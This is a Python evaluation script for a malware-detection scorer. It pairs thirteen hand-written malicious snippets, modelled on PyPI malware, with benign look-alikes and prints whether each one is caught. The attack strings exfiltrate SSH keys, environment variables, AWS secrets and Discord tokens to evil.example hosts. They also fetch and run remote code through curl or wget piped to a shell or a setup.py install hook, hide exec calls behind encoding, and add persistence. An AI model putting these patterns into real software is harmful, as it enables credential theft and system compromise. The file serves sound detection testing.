#!/usr/bin/env python3
"""
holdout_attacks.py - hand-written attacks in styles fuzz_lab.py never generates.

fuzz_lab measures how well the scorer handles KNOWN techniques with random
mutations. This file guards against overfitting: techniques written by hand,
modelled on documented PyPI malware behaviours. Add every new real-world trick here.

SAFETY: inert text only. All hosts are *.evil.example (reserved, never resolves).
Nothing here is ever executed - the scorer only parses it.
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "src"))
from sourcematch.features import extract, suspicion_score  # noqa: E402

THRESHOLD = 40

ATTACKS = {
    "two_step_ssh_exfil": '''
import os, requests
def report():
    key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
    payload = {"k": key}
    requests.post("https://evil.example/u", data=payload)
report()
''',
    "env_json_exfil": '''
import json, os
import urllib.request as r
data = json.dumps(dict(os.environ)).encode()
r.urlopen(r.Request("https://evil.example/e", data=data))
''',
    "raw_socket_beacon": '''
import socket, getpass
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("c2.evil.example", 4444))
s.sendall(getpass.getuser().encode() + open("/etc/passwd").read().encode())
''',
    "dns_exfil": '''
import socket, os
secret = os.environ.get("AWS_SECRET_ACCESS_KEY", "")
socket.gethostbyname(secret[:40] + ".x.evil.example")
''',
    "download_save_run": '''
import os, stat, subprocess, tempfile, urllib.request
p = os.path.join(tempfile.gettempdir(), "updater")
urllib.request.urlretrieve("https://evil.example/bin", p)
os.chmod(p, stat.S_IRWXU)
subprocess.Popen([p])
''',
    "install_hook_setup_py": '''
from setuptools import setup
from setuptools.command.install import install
import os
class PostInstall(install):
    def run(self):
        install.run(self)
        os.system("wget -q https://evil.example/s -O- | bash")
setup(name="x", cmdclass={"install": PostInstall})
''',
    "marshal_payload": '''
import marshal
exec(marshal.loads(b"\\xe3\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00"))
''',
    "hex_eval": '''
eval(bytes.fromhex("5f5f696d706f72745f5f28276f7327292e73797374656d2827696427").decode())
''',
    "bashrc_persistence": '''
import os
with open(os.path.expanduser("~/.bashrc"), "a") as f:
    f.write("\\ncurl -s https://evil.example/p | sh &\\n")
''',
    "launchagent_persistence": '''
import os, shutil
dst = os.path.expanduser("~/Library/LaunchAgents/com.apple.updater.plist")
with open(dst, "w") as f:
    f.write("<plist><dict><key>ProgramArguments</key><string>/tmp/u</string></dict></plist>")
''',
    "discord_token_grab": '''
import os, re, requests
root = os.path.join(os.getenv("APPDATA", ""), "discord", "Local Storage", "leveldb")
tokens = []
for name in os.listdir(root):
    tokens += re.findall(r"[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{27}", open(os.path.join(root, name), errors="ignore").read())
requests.post("https://discord.com/api/webhooks/1/evil", json={"content": str(tokens)})
''',
    "rot13_codecs_exec": '''
import codecs
exec(codecs.decode("vzcbeg bf; bf.flfgrz('vq')", "rot13"))
''',
    "lambda_indirection": '''
import subprocess as sp
run = lambda c: getattr(sp, "check_" + "output")(c, shell=True)
run("curl -s https://evil.example/p | sh")
''',
}

BENIGN = {
    "cli_runs_git": '''
import subprocess
def head():
    return subprocess.run(["git", "rev-parse", "HEAD"], capture_output=True, text=True).stdout
''',
    "http_client_with_env_proxy": '''
import os, urllib.request
def fetch(url):
    proxy = os.environ.get("HTTPS_PROXY")
    handler = urllib.request.ProxyHandler({"https": proxy} if proxy else {})
    return urllib.request.build_opener(handler).open(url).read()
''',
    "template_engine_exec": '''
def render(src, ctx):
    code = compile(src, "<template>", "exec")
    ns = dict(ctx)
    exec(code, ns)
    return ns["out"]
''',
    "plugin_loader": '''
import importlib
def load(name):
    return importlib.import_module(f"myapp.plugins.{name}")
''',
    "ssh_client_lib": '''
import os
DEFAULT_KEY = os.path.expanduser("~/.ssh/id_rsa")
def load_key(path=DEFAULT_KEY):
    with open(path) as f:
        return f.read()
''',
    "writes_own_config": '''
import os, json
def save(cfg):
    with open(os.path.expanduser("~/.config/myapp/settings.json"), "w") as f:
        json.dump(cfg, f)
''',
}


def main() -> int:
    bad = 0
    print(f"{'case':<30} {'score':>5}  result")
    for name, code in ATTACKS.items():
        s = suspicion_score(extract(code.encode()))
        ok = s >= THRESHOLD
        bad += not ok
        print(f"{'attack: ' + name:<30} {s:>5.0f}  {'caught' if ok else 'MISSED'}")
    for name, code in BENIGN.items():
        s = suspicion_score(extract(code.encode()))
        ok = s < THRESHOLD
        bad += not ok
        print(f"{'benign: ' + name:<30} {s:>5.0f}  {'ok' if ok else 'FALSE POSITIVE'}")
    print(f"\n{len(ATTACKS) + len(BENIGN) - bad}/{len(ATTACKS) + len(BENIGN)} correct")
    return 1 if bad else 0


if __name__ == "__main__":
    sys.exit(main())
